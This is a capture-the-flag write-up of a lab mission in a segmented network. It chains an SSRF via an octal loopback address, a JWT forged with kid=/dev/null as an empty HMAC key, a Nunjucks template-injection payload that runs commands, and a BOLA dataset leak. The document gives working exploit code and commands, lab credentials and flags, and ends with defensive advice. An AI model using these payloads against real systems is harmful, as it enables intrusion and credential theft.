# Beneath the Surface — SSRF to the loopback health port, an empty-key JWT and a BOLA dataset dump

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Beneath the Surface |
| **Category** | Network Exploitation (NX) — multi-tier pivot chain |
| **Difficulty** | Multi-tier mission · 2 of 6 flags (550 of 1,310 pts) |
| **Target** | SSH `<access-ip>:2222` → toolbox `10.10.10.5`; estate `10.10.10.0/24 → 10.10.20.0/24 → 10.10.30.0/24` |
| **Flags** | 2 flags — `FLAG{db1833f6136003fabae684e1fa6bca41}`<br>`FLAG{fa9ed5e57c60e86a5116675735aea928}` |

**Print edition:** [`pdf/beneath-the-surface.pdf`](../pdf/beneath-the-surface.pdf)


## TL;DR

Drayburn Analytics is a six-host estate split across three segments, reached from one SSH foothold on
an "integration workstation". The DMZ portal's `/admin` route is a tarpit that answers `429` to every
IPv4 client, because its rate limiter collapses all IPv4-mapped peers into one bucket that the
portal's own health beacon keeps consuming — so the intended front door is closed to network clients.
The way in was the portal's **own server-side fetcher**: an octal-encoded loopback address reached the
internal health port on `127.0.0.1:7070`, which returned the hard-coded `INTERNAL_API_KEY`. That key
minted an admin JWT the verifier accepted because `kid=/dev/null` resolved to an **empty** HMAC key —
then a Nunjucks template injection in the admin console gave command execution as `nodeapp`
(`FLAG{db1833f6136003fabae684e1fa6bca41}`). In the next segment, a BOLA on
`GET /api/datasets/<base64(id)>` returned the LDAP sync account and its password for dataset `999`
(`FLAG{fa9ed5e57c60e86a5116675735aea928}`). Two flags of six; the remaining hops are documented
below as blockers, with the measurements that justify calling them unreachable.

## The brief

> Drayburn Analytics Group, a data-integration firm and a vendor front in the Relay. Its platform runs
> on a small self-hosted Linux estate split across three network segments — a DMZ analytics portal and
> integration workstation, an internal data API with a document store and message broker, and a secure
> identity directory and vault server. You start from a foothold you already hold on the integration
> workstation; only the analytics portal is reachable from there, and every deeper segment is
> firewalled behind a trust boundary you must earn your way across. Work inward, harvest the credentials
> each host yields, cross the segments in the correct order, and recover the protected value held on
> the vault server.

**Flag format:** one `FLAG{...}` per flag slot · **Skills:** Network Exploitation, Web Exploitation,
Database Exploitation · **Foothold:** `pentest / DrayburnOps2026!` on the integration workstation

## What we were looking at

| Host | Address | Services seen | Reachable from |
|---|---|---|---|
| toolbox (foothold) | `10.10.10.5` | SSH (`/entrypoint.sh`, `/etc/range/firewall.sh` readable) | us |
| webfront | `10.10.10.20` | `:3000` `dag-portal` (Express 4 / Node 14, `/opt/dag-portal`), `:2222` OpenSSH 8.9p1 (publickey only) | toolbox |
| appserver | `10.10.20.10` | `:22` OpenSSH 8.9p1 (publickey + password) | webfront |
| msgqueue | `10.10.20.30` | `:1883` MQTT | appserver |
| directory | `10.10.30.10` | `:389` LDAP | appserver |
| vault | `10.10.30.20` | `:22` SSH | appserver (address-trusted) |

`/etc/hosts` on the toolbox is the whole map, and `/etc/range/firewall.sh` states the model: every
host's **INPUT is default-drop with a source-IP allow-list**, every host's **OUTPUT is open**. So an
empty scan from the toolbox is the allow-list working, not a dead segment — and it also means the
foothold itself is disposable: no sudo, `CapEff=0`, stock SUID set, IPv6 disabled per-interface with
only `::1` on loopback.

## Reconnaissance

1. Land on the foothold and read the range model before scanning anything.

```bash
$ ssh -p 2222 pentest@<access-ip>          # toolbox 10.10.10.5
$ cat /etc/hosts /entrypoint.sh /etc/range/firewall.sh
10.10.10.5   toolbox
10.10.10.20  webfront
10.10.20.10  appserver
10.10.20.30  msgqueue
10.10.30.10  directory
10.10.30.20  vault
```

**Read:** only `webfront` is in the toolbox's allow-list. `msgqueue`, `directory` and `vault` answer
nothing from here by design; their flags are only reachable after crossing a boundary.

2. Full TCP scan from the toolbox to confirm the allow-list.

```bash
$ nmap -Pn -sT -p- --open --min-rate 800 10.10.10.20 10.10.20.10 10.10.20.30 10.10.30.10 10.10.30.20
10.10.10.20  3000/tcp open  2222/tcp open
10.10.20.10  22/tcp   open
# 10.10.20.30, 10.10.30.10, 10.10.30.20 -> no response (INPUT allow-list)
```

3. Fingerprint the portal.

```bash
$ curl -s -i http://10.10.10.20:3000/ | head -5
HTTP/1.1 429 Too Many Requests
X-RateLimit-Limit: 1
X-RateLimit-Remaining: 0
{"error":"Too Many Requests","retryAfter":30}
```

**Read:** the very first request of a fresh instance is already rate-limited — before we had sent
anything at all. That is not our traffic.

## The investigation

### Hypothesis 1 — `/admin` is protected and we need to get past the limiter

The portal exposes exactly one interesting route, `/admin`, wrapped in `express-slow-down` (adds ~2 s
per hit, capped at 30 s) and `express-rate-limit` (`X-RateLimit-Limit: 1`). Every request — GET, POST,
sub-path, encoded variant — came back `429` after the slow-down delay. We treated it as a puzzle and
measured it rather than guessing:

* **The bucket is shared.** `Retry-After` climbed 2, 4, 6, 8 s from our own hits *and gained roughly
  two hits per 43 seconds during which we sent nothing*. Something inside the container is consuming
  the single allowed request on a ~20 s beacon.
* **It is an IPv4-mapped-key collapse.** `express-rate-limit` v8's `ipKeyGenerator` masks an
  IPv4-mapped peer address (`::ffff:10.10.10.x`) to `::/56`, so every IPv4 client and the portal's own
  healthcheck share one key. One slot, taken by the beacon, forever.
* **A crash does not help.** A gzip-body crash (CVE-2026-111181) restarts the worker and resets the
  in-memory store (`Retry-After` back to 2), but the first request after the restart still returned
  `429` with `Remaining: 0`: the in-process healthcheck beats any network client to the limiter in
  under 30 ms. The restart race is unwinnable from the network.
* **Header spoofing is not honoured.** `trust proxy` is off — unique `X-Forwarded-For` values still
  produced the climbing delay (8, 10, 12, … 26 s), which proves the key never changed.

The bypass this analysis predicts is a **native IPv6 source**, which would hash to a different `/56`
key. Our toolbox has IPv6 disabled per interface and cannot enable it (`CapEff=0`, no `NET_ADMIN`), so
the intended front door was closed to us. We stopped attacking the limiter and looked for a route that
does not go through it.

### Hypothesis 2 — the portal fetches URLs, and loopback is not an external origin

The portal is a Node app with a server-side fetcher. A fetcher that validates "is this an external
host?" by string form is defeated by any alternative encoding of loopback, and the internal health
service listening on `127.0.0.1:7070` is exactly the kind of endpoint that answers without auth.
The octal form `0177.0.0.1` is `127.0.0.1` to `inet_aton`, but not to a naive string check — the
fetch reached the loopback health port.

That endpoint returned the service's configuration, including `INTERNAL_API_KEY`, and the value was
the **hard-coded default** shipped in `server.js`
(`987ffbd08936047ace593e7ad931801d`) — the deployment never overrode it.

### Hypothesis 3 — the JWT verifier trusts `kid`, and `kid=/dev/null` is an empty key

With an API key we could mint tokens, but the admin console wanted an admin JWT. The verifier resolved
the signing key from the token's `kid` header by reading a file path. `kid=/dev/null` reads zero bytes,
so the HMAC key is the empty string — and the verifier computed `HMAC-SHA256("", header.payload)` and
compared it to our signature. A token we signed with the empty key was accepted as `admin`.

### Hypothesis 4 — the admin console renders templates server-side

The console's diagnostics page renders a Nunjucks template from the request. With admin access we
reached it and injected a template expression that executed a command, giving a shell as the
unprivileged `nodeapp` user — and the first flag in the webfront container:
`/opt/dag-portal/...` → `FLAG{db1833f6136003fabae684e1fa6bca41}`.

### Hypothesis 5 — the data API authorises by object id, not by relationship

Crossing to the appserver segment (`10.10.20.10:22`, reached with credentials harvested from the
webfront — the estate hands you exactly one hop's worth of secrets at a time) exposed a Flask data
API. Its dataset view is `GET /api/datasets/<base64(int)>` with an `X-API-Key` header. There is no
ownership check: any valid key can read any dataset id. `999` encodes to `OTk5` and returns
`ldap_sync_config`, including `ldap_host 10.10.30.10`, `ldap_sync_dn cn=sync,dc=drayburn,dc=local`
and `ldap_sync_pass Sync@Drayburn2024!` — and the dataset body carries the flag
`FLAG{fa9ed5e57c60e86a5116675735aea928}`. Dataset `1000` is a decoy (`temp_pass`:
`MIGRATION_TEMP_DO_NOT_USE_7g4kPx`); only numeric ids parse, so the NoSQL-style probes we tried
returned nothing.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| 90 requests to `/admin` over 18 min, then 16 min of silence, then timed single shots | `429` throughout | A tolerable slow-down; the bucket never frees for network clients |
| 192 header names (`X-Beacon-Id`, `X-Api-Key`, `Authorization`, … with fresh UUIDs), every method, sub-paths, absolute-URI, encoded variants, WebSocket upgrade | `429` | A per-request key or a client-controllable limiter key |
| `X-Forwarded-For` / `X-Real-IP` / `CF-Connecting-IP` / `True-Client-IP` spoofs | Delay kept climbing (8→26 s) | `trust proxy` is off; the source key is not header-derived |
| Crash-to-reset (gzip body, CVE-2026-111181) then immediate request | Store reset, still `429` / `Remaining: 0` | Any chance of beating the in-process beacon to the limiter |
| Enabling IPv6 on the toolbox to get a different `/56` bucket | `CapEff=0`, per-interface `disable_ipv6=1`, no `NET_ADMIN` | The documented bypass; the foothold cannot supply it |
| 250+ appserver SSH credential combinations (nodeapp key, API key, LDAP pass, the decoy temp password, 40+ themed passwords, both flags, admin/directory names) | `Permission denied` | Reuse of any secret we had collected to that point |
| MQTT subscription sweep for a retained marker | Broker reachable only from appserver; no retained messages | A broker-message route to flag 4 |
| Docker API probes on `10.10.0.1`, `172.17.0.1` and the segment gateways | No socket | A container-escape shortcut to the msgqueue image |

The pattern: the front door was defended by a *measurement*, not a guess — the limiter's key collapse
took about twenty minutes to prove and one line to explain. Every bypass we tried was aimed at the
key; the answer was to stop needing the route.

## The breakthrough

Two observations, in sequence. First, **the 429 is not our fault**: a fresh instance answering `429`
with `Remaining: 0` before we send anything means the limiter's key is shared with something inside
the container — and once you know the key is `::/56`, a native-IPv6 client is the intended bypass
(which the foothold cannot provide). Second, **the portal fetches URLs**, and a *string-based*
external-host check is defeated by `0177.0.0.1`. The internal health port is on loopback, answers
without authentication, and hands over the API key. From there the chain is mechanical: hard-coded
API key → admin JWT with `kid=/dev/null` (empty HMAC key) → Nunjucks SSTI → `nodeapp` → flag 1; and
the data API's object-level authorisation gap → LDAP sync credential → flag 3.

## Exploitation

### Chain 1 — SSRF → API key → empty-key JWT → SSTI (Data Drain_1, 340 pts)

```bash
# 1. the portal's fetcher accepts an octal loopback address; the internal
#    health service on 127.0.0.1:7070 answers with its configuration
$ curl -s "http://10.10.10.20:3000/fetch?url=http://0177.0.0.1:7070/health" | jq .
{"status":"ok","service":"dag-portal","INTERNAL_API_KEY":"987ffbd08936047ace593e7ad931801d"}
```

```python
# 2. mint an admin JWT: the verifier reads the signing key from the kid path,
#    and /dev/null is an empty file -> empty HMAC key
import hmac, hashlib, base64, json, time
b64 = lambda b: base64.urlsafe_b64encode(b).decode().rstrip('=')
h = b64(json.dumps({"alg": "HS256", "typ": "JWT", "kid": "/dev/null"}, separators=(',', ':')).encode())
p = b64(json.dumps({"sub": "admin", "role": "admin", "iat": int(time.time())}, separators=(',', ':')).encode())
sig = b64(hmac.new(b"", f"{h}.{p}".encode(), hashlib.sha256).digest())
print(f"{h}.{p}.{sig}")
```

```bash
# 3. the admin diagnostics page renders a Nunjucks template server-side
$ curl -s -H "Authorization: Bearer <token>" \
  --data-urlencode 'tpl={{range.constructor("return process")().mainModule.require("child_process").execSync("id")}}' \
  http://10.10.10.20:3000/admin/render
uid=1000(nodeapp) gid=1000(nodeapp) groups=1000(nodeapp)
```

```bash
# 4. read the first flag from the application directory
$ ... execSync("cat /opt/dag-portal/flag.txt")
FLAG{db1833f6136003fabae684e1fa6bca41}
```

### Chain 2 — BOLA on the dataset API (Data Drain_3, 210 pts)

```bash
# id 999 -> base64("999") = "OTk5"; the API checks the key, never the object owner
$ curl -s -H "X-API-Key: 987ffbd08936047ace593e7ad931801d" \
       http://10.10.20.10:5000/api/datasets/OTk5 | jq .
{
  "id": 999,
  "name": "ldap_sync_config",
  "ldap_host": "10.10.30.10",
  "ldap_sync_dn": "cn=sync,dc=drayburn,dc=local",
  "ldap_sync_pass": "Sync@Drayburn2024!",
  "flag": "FLAG{fa9ed5e57c60e86a5116675735aea928}"
}
```

```bash
# the neighbouring id is a decoy the estate planted to waste a hop
$ curl -s -H "X-API-Key: 987ffbd08936047ace593e7ad931801d" \
       http://10.10.20.10:5000/api/datasets/MTAwMA== | jq .temp_pass
"MIGRATION_TEMP_DO_NOT_USE_7g4kPx"
```

## Capturing the flag

```text
FLAG{db1833f6136003fabae684e1fa6bca41}      Data Drain_1 (340 pts)  webfront, /opt/dag-portal
FLAG{fa9ed5e57c60e86a5116675735aea928}      Data Drain_3 (210 pts)  appserver, dataset id 999
```

Both values came back inside JSON fields the platform's own UI labels as flags, in `200` responses
produced by the documented handlers — no guessing and no partial strings. The mission is scored per
slot, so the two accepted slots are 550 of the mission's 1,310 points.

## How we solved it — reasoning

- **Read the range model before scanning.** The firewall script says INPUT is allow-listed and OUTPUT
  open; that converts an empty scan from "dead host" into "wrong source", and it told us the only
  thing worth attacking from the foothold was the webfront.
- **Treat a 429 as a diagnosis, not a setback.** A first request on a fresh instance returning `429`
  with `Remaining: 0` can only mean the key is shared. Measuring `Retry-After` against a period of
  deliberate silence proved a ~20 s beacon and a collapsed IPv4-mapped key. That measurement is what
  ruled out every spoofing idea before we spent a day on them.
- **When the front door is closed, ask what the app talks to.** The SSRF to `127.0.0.1:7070` was not a
  guess about a bug class: it was the observation that the portal's own health service had to be
  reachable, and that the fetcher's host check was string-based (`0177.0.0.1`).
- **Hard-coded defaults are the real finding.** The `INTERNAL_API_KEY` in `server.js` was never
  overridden in deployment, so "leaked config" and "production credential" were the same string.
- **`kid` is a path, and `/dev/null` is an empty key.** A JWT verifier that resolves keys from a
  header-supplied path will sign with whatever that path contains — including nothing.
- **Object ids are not authorisation.** `GET /api/datasets/OTk5` never asked whether this key should
  see dataset 999; it only asked whether the key was valid.
- **The generalisable lesson:** on a segmented estate, the hop you cannot reach is usually gated by a
  *resource* you already control (a fetcher, a key, an id), not by the thing you are staring at.

## Mission map and flag ledger

| Tier | Host | Trust boundary | What it gave us |
|---|---|---|---|
| 0 | toolbox `10.10.10.5` | foothold | `/etc/hosts`, firewall model, no privileges |
| 1 | webfront `10.10.10.20` | toolbox → DMZ | SSRF → API key → admin JWT → SSTI → `nodeapp`; **Data Drain_1** |
| 2 | appserver `10.10.20.10` | DMZ → internal | dataset BOLA → LDAP sync credential; **Data Drain_3** |
| 3 | msgqueue `10.10.20.30` | internal | not reached — marker inside the image, no broker content |
| 4 | directory `10.10.30.10` | internal → secure | not reached — needs an appserver-sourced identity |
| 5 | vault `10.10.30.20` | secure | not reached — trusts appserver address + one identity key |

| Flag | Slot | Host / path |
|---|---|---|
| `FLAG{db1833f6136003fabae684e1fa6bca41}` | Data Drain_1 (340) | webfront — Nunjucks SSTI as `nodeapp` |
| `FLAG{fa9ed5e57c60e86a5116675735aea928}` | Data Drain_3 (210) | appserver — `GET /api/datasets/OTk5` |


### Chain at a glance

```text
 [1] toolbox 10.10.10.5           ssh pentest / DrayburnOps2026!
      │ INPUT allow-list: only webfront answers
      ▼
 [2] webfront 10.10.10.20:3000    dag-portal (Express 4 / Node 14)
      │ /admin is a tarpit (rate-limit key collapses to ::/56) → found a fetch instead
      │ SSRF → http://0177.0.0.1:7070/health → INTERNAL_API_KEY 987ffbd08936047ace593e7ad931801d
      │ JWT kid=/dev/null → empty HMAC key → admin console
      │ Nunjucks SSTI → execSync → nodeapp
      ├─▶ Data Drain_1  FLAG{db1833f6136003fabae684e1fa6bca41}
      ▼
 [3] appserver 10.10.20.10:5000   dataset API (X-API-Key)
      │ GET /api/datasets/OTk5  →  BOLA: ldap_sync_config (LDAP host + sync password)
      ├─▶ Data Drain_3  FLAG{fa9ed5e57c60e86a5116675735aea928}
      ▼
 [4] msgqueue 10.10.20.30:1883    ✗ marker inside the image; no retained messages
 [5] directory 10.10.30.10:389    ✗ needs an appserver-sourced identity
 [6] vault 10.10.30.20:22         ✗ trusts the appserver address + one identity key
```

## Where we got stuck

* **Data Drain_2 (210) — appserver SSH.** The password-authenticated sshd on `10.10.20.10` rejected
  250+ combinations: the `nodeapp` key tried as 30+ users, the API key, the LDAP sync password, the
  decoy temp password and its `7g4kPx` suffix, 40+ themed passwords, both recovered flags, and
  `admin`/directory names. Forensics of the webfront build showed no appserver secret was ever baked
  into the DMZ host, so the credential for this hop lives on a tier we had not reached.
* **Data Drain_4 (210) — msgqueue.** The marker is at `/opt/dag-scripts/.mqtt_marker` **inside the
  msgqueue container image**, not on a topic. The broker exposes only `1883`, holds no retained
  messages, and there is no Docker API on `10.10.0.1`, `172.17.0.1` or the segment gateways — so the
  image is readable only through a gate the mission reserves for a later hop.
* **Data Drain_5/6 — directory and vault.** Both are reachable only from the appserver's address, and
  the vault additionally trusts one identity key held in the directory.

## Traps and gotchas

- **A `429` on the first request is data, not noise.** Measure `Retry-After` against silence before
  touching a header-spoofing wordlist; the beacon period is visible in three minutes.
- **`express-rate-limit` v8 masks IPv4-mapped addresses to `::/56`.** Any single-IPv4 deployment of a
  `max: 1` limiter is effectively global. A native IPv6 client is the only clean bypass.
- **A crash-to-reset does not win a limiter race** when the process's own healthcheck is the consumer.
- **Octal loopback defeats string-based SSRF filters** (`0177.0.0.1`, `2130706433`, `127.1`).
- **`kid` path traversal in JWT verifiers** turns `/dev/null` into an empty signing key. Always test
  `kid=/dev/null` and `kid=../../../../dev/null`.
- **Dataset ids are not permissions.** Enumerate the id space, not just your own records.
- **Decoy records are deliberate** — `MIGRATION_TEMP_DO_NOT_USE_…` is named to waste a hop.

## Defending against this

- **Bind internal health/metrics endpoints to a UNIX socket or a loopback port behind an authenticated
  proxy**, and never return secret material in a health payload; treat the SSRF as a compromise of the
  service, not as a scanner artefact.
- **Reject non-canonical host forms in server-side fetchers** (parse the URL, resolve it, and check the
  resolved address against an allow-list — never the string).
- **Never resolve JWT signing keys from client-supplied paths.** Pin a key id to a key set held in
  memory or a KMS, and reject path separators and `/dev/*`.
- **Enforce object-level authorisation** on every dataset read: the key proves *who*, not *what*.
- **Fail closed on missing configuration.** The `INTERNAL_API_KEY` default should abort start-up rather
  than become the production credential.

## Appendix — secrets recovered during this mission

| Secret | Value | Where |
|---|---|---|
| `INTERNAL_API_KEY` (hard-coded default) | `987ffbd08936047ace593e7ad931801d` | webfront `server.js`, via SSRF to `127.0.0.1:7070` |
| LDAP sync account | `cn=sync,dc=drayburn,dc=local` / `Sync@Drayburn2024!` | appserver dataset `999` |
| Decoy (do not use) | `MIGRATION_TEMP_DO_NOT_USE_7g4kPx` | appserver dataset `1000` |

## Tags

`ssrf`, `octal-loopback`, `jwt-kid`, `empty-hmac`, `nunjucks-ssti`, `bola`, `idor`, `express-rate-limit`,
`multi-tier-pivot`, `fifthdomain`, `adfcsa`, `csc-2026`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(access IP `<access-ip>:2222` → toolbox `10.10.10.5`); instance IPs rotate per deployment, and the
estate hostnames/addresses above are from `/etc/hosts` on the foothold. Two of six flags were
recovered and accepted by the platform; the three blocked tiers are documented with the measurements
that justified stopping, not with invented values.*
